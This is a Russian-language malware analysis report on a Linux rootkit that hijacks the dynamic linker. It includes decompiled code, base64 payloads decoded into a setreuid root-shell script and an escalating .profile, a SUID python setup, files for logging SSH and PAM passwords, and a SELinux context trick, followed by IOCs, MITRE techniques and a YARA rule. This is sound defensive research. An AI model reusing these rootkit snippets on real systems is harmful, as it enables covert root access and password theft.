# Технический отчёт о файле `f1612924814ac73339f777b48b0de28b716d606e142d4d3f4308ec648e3f56c8.elf`


# Метаданные

В ходе исследования полученного сэмпла и анализа его декомпилированого кода, целевой объект был мной идентифицирован как `руткит` для семейства unix-подобных операционных систем.

```json
{
    "data": {
        "Info": {
            "Architecture": "AMD64",
            "Endianness": "LE",
            "Extension": "elf",
            "File name": "C:/Users/Jfisto/Desktop/Sandbox/f1612924814ac73339f777b48b0de28b716d606e142d4d3f4308ec648e3f56c8/f1612924814ac73339f777b48b0de28b716d606e142d4d3f4308ec648e3f56c8.elf",
            "File type": "ELF64",
            "MIME": "application/x-elf",
            "Mode": "64-bit",
            "Operation system": "Linux(ABI: 2.6.18)",
            "Size": "891293",
            "String": "ELF64",
            "Type": "EXEC"
        }
    }
},
{
    "detects": [
        {
            "filetype": "ELF64",
            "info": "",
            "offset": "0",
            "parentfilepart": "Header",
            "size": "891293",
            "values": [
                {
                    "info": "",
                    "name": "GCC",
                    "string": "Compiler: GCC ((GNU) 4.4.7 20120313 (Red Hat 4.4.7-23))",
                    "type": "compiler",
                    "version": "(GNU) 4.4.7 20120313 (Red Hat 4.4.7-23)"
                }
            ]
        }
    ]
}
```
 

- Размер: 891293 байт (870.4 КБ)
- SHA-256: f1612924814ac73339f777b48b0de28b716d606e142d4d3f4308ec648e3f56c8
- MD5: 67048a69a007c37f8be5d01a95f6a026
- База: 0x400000 | функций: 1247 (библиотечных: 0) | строк: 1123
- Упаковка: 0/100
- Теги: сетевая активность, анти-анализ, доступ к учётным данным, кодированные данные
- Стартовый адрес: 0x400380 (совпадает с методом \_start); записей entry/экспортов: 870; TLS-колбэков: 0

Значения энтропии ниже ~7.2 для исполняемых секций типичны для не сжатых/не зашифрованных данных.

## Описание работы сэмпла

Данный сэмпл представляет собой программу управления, с точкой входа в методе main().

Если первый аргумент равен `"newpath"`, программа вызывает `swap_ldpath(старый_путь, новый_путь)`, тем самым меняя в системном компоновщике путь к файлу конфигурации руткита без необходимости перекомпановки.

```C
  if ( argv[1] && !strcmp(argv[1], "newpath") )
  {
    swap_ldpath(argv[2], argv[3]);
    exit(0);
  }
```

Сперва происходит проверка, что старый и новый путь не `null`.

```C
  if ( !a1 || !a2 )
    exit(-1);
  _readlink("/lib64/ld-linux-x86-64.so.2", dest, 255);
  if ( dest[0] != 47 )
  {
    sprintf((unsigned int)src, (unsigned int)"/lib64/%s", (unsigned int)dest, (unsigned int)"/lib64/%s", v2, v3, a2);
    strcpy(dest, src);
  }
  if ( (int)_stat(dest, v18) < 0 )
  {
    IO_puts("stat error");
    exit(0);
  }
```

В Linux `/lib64/ld-linux-x86-64.so.2` является символической ссылкой на реальный бинарный файл `ld-2.*.so` или `/usr/lib/x86_64-linux-gnu/ld-linux-x86-64.so.2`, который становится известен путем вызова метода `readlink`. Получив настоящий системный файл, происходит проверка на относительный путь, где `47` — это ASCII-код символа `'/'`, который стоит в начале строки dest. Если это не так, то функция дописывает префикс `"/lib64/"`. Также происходит проверка размера целевого бинарного файла загрузчика (насколько я помниаю, это делается для того, чтобы не учесть смещение)

Поскольку Linux не дает редактировать системный файл прямо на лету (он занят запущенными программами и подобные попытки вызовут ошибку ядра), функция копирует его во временный файл `/lib/lib0UZ0LfvWZ.so`, сохраняя все системные права доступа (`-p`).

```C
sprintf(src,"cp -p %s /lib/lib0UZ0LfvWZ.so",dest);
_libc_system(src);
```

После успешного завершения копирования, руткит открывает эту временную копию и проецирует её содержимое в память, чтобы с ней можно было работать как с обычным массивом байтов.

```C
v22 = _libc_open("/lib/lib0UZ0LfvWZ.so", 2, v6);
v20 = _mmap(0, v19, 3, 1, v22, 0);
```

Далее руткит находит в байтах файла старый путь (`a1`, например `/etc/ld.so.preload`) и прямо поверх него записывает новый `strcpy(v21, v15)`. Если старый путь не найден — удаляет временный файл и выходит.

```C
  if ( v21 == (char *)-1LL )
    exit(3);
  _printf((unsigned int)"oldpath: %s newpath: %s\n", a1, v14, a1, v7, v8, v14);
  v9 = strlen(a1);
  v21 = (char *)memmem(v20, v19, a1, v9);
  if ( !v21 )
  {
    IO_puts("can't locate oldpath");
    _unlink("/lib/lib0UZ0LfvWZ.so");
    exit(-1);
  }
  strcpy(v21, v15);
```

Сохраняет изменения в памяти (`_munmap`) и командой `mv` заменяет оригинальный системный загрузчик своей пропатченной копией. С этого момента все новые программы в системе будут запускаться через измененный файл.

```C
_munmap(v20, v19);
sprintf(src, "mv /lib/lib0UZ0LfvWZ.so %s", dest);
return _libc_system(src);
```

Далее руткит использует миграцию в новую директорию, которую создает с правами `755` (493 в десятичной).

```C
if ( argv[1] && !strcmp(argv[1], "mov") )
  {
    if ( !argv[2] )
    {
      IO_puts("specify dir");
      exit(0);
    }
    if ( argv[3] )
      v16 = argv[3];
    _mkdir(argv[2], 493);
    ...
}
```

Выгружает/копирует туда тело библиотеки (`load_ld`), по умолчанию называя её `libdl.so`

```C
if ( v16 )
      LODWORD(v4) = (_DWORD)v16;
    else
      v4 = "libdl.so";
    _snprintf((unsigned int)v13, 256, (unsigned int)"%s/%s", (unsigned int)argv[2], (_DWORD)v4, v3, (char)argv);
    load_ld(v13);
```

Метод `load_ld()` является распаковщиком и установщиком основной вредоносной библиотеки на диск. Она проверяет совместимость с системой и читает системный файл `/proc/version`, чтобы узнать, на какой ОС её запустили, выгружает зашитый внутри бинарника файл руткита и маскирует его под «невидимого» владельца.

```C
 __int64 v1; // rdx
  char haystack[268]; // [rsp+10h] [rbp-110h] BYREF
  unsigned int v4; // [rsp+11Ch] [rbp-4h]

  if ( !(unsigned int)check_ld_version() )
    exit(-1);
  v4 = _libc_open("/proc/version", 0, v1);
  _libc_read(v4, haystack, 256);
  _libc_close(v4);
  if ( strstr(haystack, "Debian") )
  {
    IO_puts((__int64)"Installing for Debian");
  }
  else if ( strstr(haystack, "Ubuntu") )
  {
    IO_puts((__int64)"Installing for Ubuntu");
    ...
}
```

Сперва проверяет версию системного загрузчика (`ld-linux-x86-64.so.2`) в Linux и возвращает значения `true` или `false`, для принятия решения о дальнейшей работе, чтобы не положить кривым патчем систему.

```C
_BOOL8 check_ld_version()
{
  int v0; // ecx
  int v1; // r8d
  int v2; // r9d
  char haystack[256]; // [rsp+0h] [rbp-110h] BYREF
  __int64 v5; // [rsp+100h] [rbp-10h]
  char *v6; // [rsp+108h] [rbp-8h]

  v5 = _new_popen("ls -l /lib64/ld-linux-x86-64.so.2", "r");
  IO_fread(haystack, 1, 255, v5);
  v6 = strstr(haystack, "ld-2.");
  if ( v6 )
  {
    if ( v6[5] <= 52 && v6[6] == 46 )
    {
      _printf((unsigned int)"ld error: %s\n", (unsigned int)haystack, (unsigned int)haystack, v0, v1, v2, haystack[0]);
      return override_version != 0;
    }
    else
    {
      return 1;
    }
  }
  else
  {
    _printf((unsigned int)"ld: %s\n", (unsigned int)haystack, (unsigned int)haystack, v0, v1, v2, haystack[0]);
    return 0;
  }
}
```

Далее удаляет старую версию файла по переданному пути `a1`, если он там уже был `_unlink`. После чего создает новый файл с правами `644` (`420` в десятичной системе) и записывает в него массив байт `rkld_so` длиной `rkld_so_len`.

```C
_unlink(a1);
v4 = _libc_open(a1, 66, 420);
_libc_write(v4, &rkld_so, (unsigned int)rkld_so_len);
```

Назначает файлу владельца root (UID 0) и тот же самый «магический» GID `920366`. Как только руткит активируется, он будет скрывать от администратора все файлы и процессы с этим GID.

```C
_fchown(v4, 0, 920366);
_libc_close(v4);
return build_root();
```

Метод `build_root()` создает в скрытой директории `/lib/libntpVnQE6mk/` автономную домашнюю среду для злоумышленника.

```C
 if ( (int)_stat("/lib/libntpVnQE6mk/.boot.sh", v1) < 0 )
  {
    v2 = _libc_open("/lib/libntpVnQE6mk/.boot.sh", 66, 493);
    _libc_close(v2);
  }
  _libc_system("chown -R 920366:920366 /lib/libntpVnQE6mk/");
```

Здесь происходит проверка на наличие файла `/lib/libntpVnQE6mk/.boot.sh` и его создание в случае отсутствия такового. Отметим, что файл делается исполняемым и ему назначаются владелец и группа с магическим числом `920366`

```C
_libc_system( "mkdir /lib/libntpVnQE6mk/bin; cp /usr/bin/python /lib/libntpVnQE6mk/bin/python; chmod 4755 /lib/libntpVnQE6mk/bin/python"); _libc_system( "echo aW1wb3J0IG9zCm9zLnNldHJldWlkKDAsMCkKb3MuZXhlY3YoIi9iaW4vYmFzaCIsICgiL2Jpbi9iYXNoIiwgIi1pIikpCg==|base64 -di > /" "lib/libntpVnQE6mk/bin/escalator");
_libc_system( "echo IyEvYmluL2Jhc2gKaWYgWyAiJChpZCAtdSkiIC1uZSAwIF0gOyB0aGVuCiAgIGVjaG8gIldlbGNvbWUgdG8gJChob3N0bmFtZSkuIFlvdSBhcmU" "gR0lEICQoaWQgLWcpLCBVSUQgJChpZCAtdSkgYW5kIGFib3V0IHRvIGJlIGVzY2FsYXRlZCB0byBVSUQgMC4iCiAgIGV4ZWMgfi9iaW4vcHl0aG9uIH4" "vYmluL2VzY2FsYXRvcgpmaQpQUzE9J1tcdUBcaCBcV11cJCAnCg==|base64 -di > /lib/libntpVnQE6mk/.profile; chown 920366:920366 " "/lib/libntpVnQE6mk/.profile; chmod +x /lib/libntpVnQE6mk/.profile;ln -s /lib/libntpVnQE6mk/.profile /lib/libntpVnQE6mk/.bashrc");
```

После декодирования Base64 содержимое, получим python-скрипт инструкции и bash скрипт профиля  `/lib/libntpVnQE6mk/.profile`.

```python
import os
os.setreuid(0,0)
os.execv("/bin/bash", ("/bin/bash", "-i"))
```

```bash
#!/bin/bash
if [ "$(id -u)" -ne 0 ] ; then
   echo "Welcome to $(hostname). You are GID $(id -g), UID $(id -u) and about to be escalated to UID 0."
   exec ~/bin/python ~/bin/escalator
fi
PS1='[\u@\h \W]\$ '
```

Когда злоумышленник подключается к серверу по SSH под непривилегированной учетной записью (которой руткит подменяет домашнюю директорию на `/lib/libntpVnQE6mk`), оболочка автоматически запускает `.profile / .bashrc`. Скрипт видит, что текущий `UID != 0`, запускает SUID-Python со скриптом `escalator` и мгновенно выдает интерактивный шелл от имени `root` без ввода паролей.

```C
 v2 = _libc_open("/lib/libntpVnQE6mk/.logpam", 66, 420);
  _libc_close(v2);
  v2 = _libc_open("/lib/libntpVnQE6mk/sshpass.txt", 66, 420);
  _libc_close(v2);
  setxattr("/lib/libntpVnQE6mk/sshpass.txt", "security.selinux", "unconfined_u:object_r:sshd_tmp_t:s0", 36, 0);
  v2 = _libc_open("/lib/libntpVnQE6mk/sshpass2.txt", 66, 511);
  _libc_close(v2);
  setxattr("/lib/libntpVnQE6mk/sshpass2.txt", "security.selinux", "unconfined_u:object_r:sshd_tmp_t:s0", 36, 0);
  v2 = _libc_open("/lib/libntpVnQE6mk/.ports", 64, 420);
  _fchown(v2, 0, 920366);
  _libc_close(v2);
```

Далее создаются файлы с правами `644`: `.logpam` для записи паролей, перехваченных через модули аутентификации PAM и `sshpass.txt` для логирования SSH-паролей. Кроме того, создается файл с правами `511` `sshpass2.txt`, видимо для того, чтобы перехваченные пароли могли записываться даже в случае работы процессов с пониженными привилегиями.

Команда ниже вроде как указывает на принудительное навешивание контекста безопасности SELinux. Это связано с тем, что в SELinux (RHEL, CentOS) процессу `sshd` запрещено делать записи в посторонние файлы. Данный способ подмены позволяет обойти данное ограничение и позволяет скомпрометированному `sshd` записывать украденные пароли в целевые файлы без генерации предупреждений в системном журнале.

```C
return setxattr("/lib/libntpVnQE6mk/.ports", "security.selinux", "unconfined_u:object_r:sshd_tmp_t:s0", 36, 0);
```

Данный руткит содержит дополнительные режимы запуска:
- `sh` (`rkload_shm())` - загружает вирус напрямую в оперативную память, вообще не сохраняя файлов на жесткий диск.

```C
__int64 rkload_shm()
{
  unsigned int v1; // [rsp+9Ch] [rbp-4h]

  _libc_system("mkdir /dev/shm/ldx");
  _libc_chown("/dev/shm/ldx", 0, 920366);
  IO_puts((__int64)"new sh");
  _unlink("/lib/libntpVnQE6mk/.l");
  _libc_system("cp -p %s /dev/shm/ldx/.backup_ld.so", nullptr);
  patch_ld(1, 1);
  _libc_system("mv /lib/libntpVnQE6mk/libdl.so /dev/shm/ldx");
  load_ld((__int64)"/dev/shm/ldx/libdl.so");
  v1 = _libc_open("/dev/shm/ldx/.l", 66, 420);
  _libc_write(v1, "/dev/shm/ldx/libdl.so\n", 22);
  return _libc_close(v1);
}
```

- `-O (override_version = 1)` - заставляет программу пропатчить систему, даже если версия Linux не совпадает с ожидаемой.

```C
if ( argv[1] && !strcmp(argv[1], "-O") )
    override_version = 1
```

- `-u (rkld_update())` - запускает встроенный механизм обновления закладки

```C
__int64 rkld_update()
{
  _BYTE v1[152]; // [rsp+0h] [rbp-A0h] BYREF
  const char *v2; // [rsp+98h] [rbp-8h]

  if ( (unsigned int)_stat("/lib/libntpVnQE6mk/libdl.so", v1) )
  {
    if ( !(unsigned int)_stat("/dev/shm/ldx/libdl.so", v1) )
      v2 = "/dev/shm/ldx/libdl.so";
  }
  else
  {
    v2 = "/lib/libntpVnQE6mk/libdl.so";
  }
  return load_ld((__int64)v2);
}
```

## Обновление ВПО выглядит следующим образом:

```C
if ( !(unsigned int)_stat("/dev/shm/ldx", v14) )
  {
    IO_puts("shm update");
    load_ld("/dev/shm/ldx/libdl.so");
    exit(0);
  }
```

`/dev/shm/` - это виртуальный диск, который живет только в оперативной памяти и после перезагрузки он исчезнет. В случае если `ldx` содержится в директории, из него подгружается актуальная версия руткита, через метод `load_ld()` описанный выше, и завершает работу.

## Распространение

Программа пытается найти свою секретную папку `/lib/libntpVnQE6mk`, если ее нет, то она создается, ей навешивается "магический" владелец(позже все файлы владельца `920366` будут скрыты руткитом). 

```C
if ( (unsigned int)_stat("/lib/libntpVnQE6mk", v14) )
  {
    IO_puts("new hdd");
    _libc_system("mkdir /lib/libntpVnQE6mk");
    _libc_chown("/lib/libntpVnQE6mk", 0, 920366);
    backup_ld();
  }
```

Метод `backup_ld()` делает резервную копию настоящего системного загрузчика, чтобы не сломать систему.

```C
__int64 backup_ld()
{
...
  memset(dest, 0, sizeof(dest));
  _readlink("/lib64/ld-linux-x86-64.so.2", dest, 255);
  if ( dest[0] != 47 )
  {
    sprintf(src,"/lib64/%s",dest, "/lib64/%s");
    strcpy(dest, src);
  }
  _stat(dest, v7);
  sprintf(src,"cp %s /lib/libntpVnQE6mk/.backup_ld.so",dest);
  return _libc_system(src);
}
```

## Самоуничтожение

Вредонос может получать на вход следующие флаги:

```C
if ( argc > 1 )
  {
    if ( !strcmp(argv[1], "shred") )
    {
      unload_ld();
      exit(0);
    }
    if ( !strcmp(argv[1], "-o") )
      v18 = 1;
  }
```

- `shared` - при котором руткит удаляет себя и возвращает на место оригинальный системный загрузчик из резервной копии.

```C
__int64 unload_ld()
{
...
  memset(dest, 0, 0x100u);
  _unlink("/lib/libntpVnQE6mk/.l");
  _readlink("/lib64/ld-linux-x86-64.so.2", dest, 255);
  if ( dest[0] != 47 )
  {
    sprintf((unsigned int)src, (unsigned int)"/lib64/%s", (unsigned int)dest, (unsigned int)"/lib64/%s", v0, v1, src[0]);
    strcpy(dest, src);
  }
  sprintf(
    (unsigned int)src,
    (unsigned int)"mv /lib/libntpVnQE6mk/.backup_ld.so %s",
    (unsigned int)dest,
    (unsigned int)"mv /lib/libntpVnQE6mk/.backup_ld.so %s",
    v0,
    v1,
    src[0]);
  return _libc_system(src);
}
```

- `-o` - если вышло обновление Linux и перезаписало взломанный системный файл на чистый, тогда выставляется флаг `v18=1`, проверка которого запускает метод `patch_ld()`, который обновит взлом системного загрузчика. Если же система была заражена первично `v17=1`, создается скрытый файл `/lib/libntpVnQE6mk/.l`, с правами `644` и запускается метод взлома системного загрузчика.

```C
if ( v17 )
  {
    v19 = _libc_open("/lib/libntpVnQE6mk/.l", 66, 420);
    _libc_write(v19, "/lib/libntpVnQE6mk/libdl.so\n", 28);
    _libc_close(v19);
    patch_ld(v18, 0);
  }
  else if ( v18 )
  {
    patch_ld(v18, 0);
  }
```


## Индикаторы компрометации

### Файлы и каталоги

```
/lib/libntpVnQE6mk/                 (владелец root:920366)
/lib/libntpVnQE6mk/libdl.so         (руткит, ELF DYN)
/lib/libntpVnQE6mk/.l
/lib/libntpVnQE6mk/.boot.sh
/lib/libntpVnQE6mk/.logpam
/lib/libntpVnQE6mk/sshpass.txt
/lib/libntpVnQE6mk/sshpass2.txt
/lib/libntpVnQE6mk/.ports
/lib/libntpVnQE6mk/bin/python       (SUID root копия python)
/lib/libntpVnQE6mk/bin/escalator
/lib/libntpVnQE6mk/.profile
/lib/libntpVnQE6mk/.bashrc
/dev/shm/ldx/.backup_ld.so
/dev/shm/ldx/
/dev/shm/ldx/.l
```

### Признаки в системе

* `/lib64/ld-linux-x86-64.so.2` содержит строку `/lib/libntpVnQE6mk/.l` или `/dev/shm/ldx/.l` и второй экземпляр `/etc/ld.so.preload` в конце файла; файл отличается от пакетного (проверка `rpm -V glibc/debsums`);
* записи в `/etc/passwd`/`/etc/group` с UID или GID `920366`;
* процессы с GID `920366`; файлы/каталоги с GID `920366` (`find / -gid 920366`);
* SELinux-контекст `sshd_tmp_t` на файлах вне `/tmp`;

### Hash

```
основной файл   SHA-256 F1612924814AC73339F777B48B0DE28B716D606E142D4D3F4308EC648E3F56C8
встроенная .so  SHA-256 D6E4A44EE5855E483536A8B88C60F27C369C0D98E9ACA7EB2D586F92CF4A152B
```

### TTP

| Тактика (Tactic)                   | ID техники | Название техники                                         | Артефакт из кода                                                           |
| ---------------------------------- | ---------- | -------------------------------------------------------- | -------------------------------------------------------------------------- |
| Persistence / Privilege Escalation | T1574.006  | Dynamic Linker Hijacking                                 | Бинарный патчинг `/lib64/ld-linux-x86-64.so.2` (`patch_ld`, `swap_ldpath`) |
| Defense Evasion                    | T1014      | Rootkit                                                  | Сокрытие объектов через магический GID `920366`                            |
| Defense Evasion                    | T1036.005  | Masquerading: Match Legitimate Resource Name or Location | Имена `libdl.so`, `/lib/libntpVnQE6mk`, `/lib/lib0UZ0LfvWZ.so`             |
| Defense Evasion                    | T1564.001  | Hidden Files and Directories                             | Скрытый конфиг `/lib/libntpVnQE6mk/.l`                                     |
| Defense Evasion                    | T1070.004  | File Deletion                                            | Команда самоудаления `shred` (`unload_ld`) и `_unlink`                     |
| Execution                          | T1059.004  | Unix Shell                                               | Вызовы `_libc_system("cp -p ...")`, `_libc_system("mv ...")`               |
### YARA

```yara
rule mal_f1612924814ac73339f777b48b0de28b716d606e142d4d3f4308ec64
{
    meta:
        description = "Черновик правила, создан IDACollectorPlugin"
        author = "IDACollectorPlugin"
        date = "2026-11-24"
        sample = "f1612924814ac73339f777b48b0de28b716d606e142d4d3f4308ec648e3f56c8.elf"
        sha256 = "f1612924814ac73339f777b48b0de28b716d606e142d4d3f4308ec648e3f56c8"
    strings:
        $s2 = "/lib/libntpVnQE6mk/.boot.sh"
        $s3 = "chown -R 920366:920366 /lib/libntpVnQE6mk/"
        $s4 = "/lib/libntpVnQE6mk/.logpam"
        $s5 = "/lib/libntpVnQE6mk/sshpass.txt"
        $s6 = "unconfined_u:object_r:sshd_tmp_t:s0"
        $s7 = "security.selinux"
        $s8 = "/lib/libntpVnQE6mk/sshpass2.txt"
        $s9 = "/lib/libntpVnQE6mk/.ports"
        $s10 = "ls -l /lib64/ld-linux-x86-64.so.2"
        $s11 = "Installing for CentOS 5.x"
        $s12 = "Installing for CentOS 6.x"
        $s13 = "aW1wb3J0IG9zCm9zLnNldHJldWlkKDAsMCkKb3MuZXhlY3YoIi9iaW4vYmFzaCIsICgiL2Jpbi9iYXNoIiwgIi1pIikpCg=="
        $f1 = "build_root"
		$f2 = "check_ld_version"
		$f3 = "load_ld"
		$f4 = "unload_ld"
		$f5 = "patch_ld"
		$f6 = "rkload_shm"
		$f7 = "rkld_update"
		$f8 = "backup_ld"
		$f9 = "swap_ldpath"
    condition:
        5 of ($s*) and 4 of ($f*)
}
```

### Strings (подозрительные допом)

`pam_authenticate`
`pam_get_item
`getpeername`
`clean_ports`
`pam_get_password`
`pam_acct_mgmt`
`pam_open_session`
`pam_get_password`
`pcap_loop`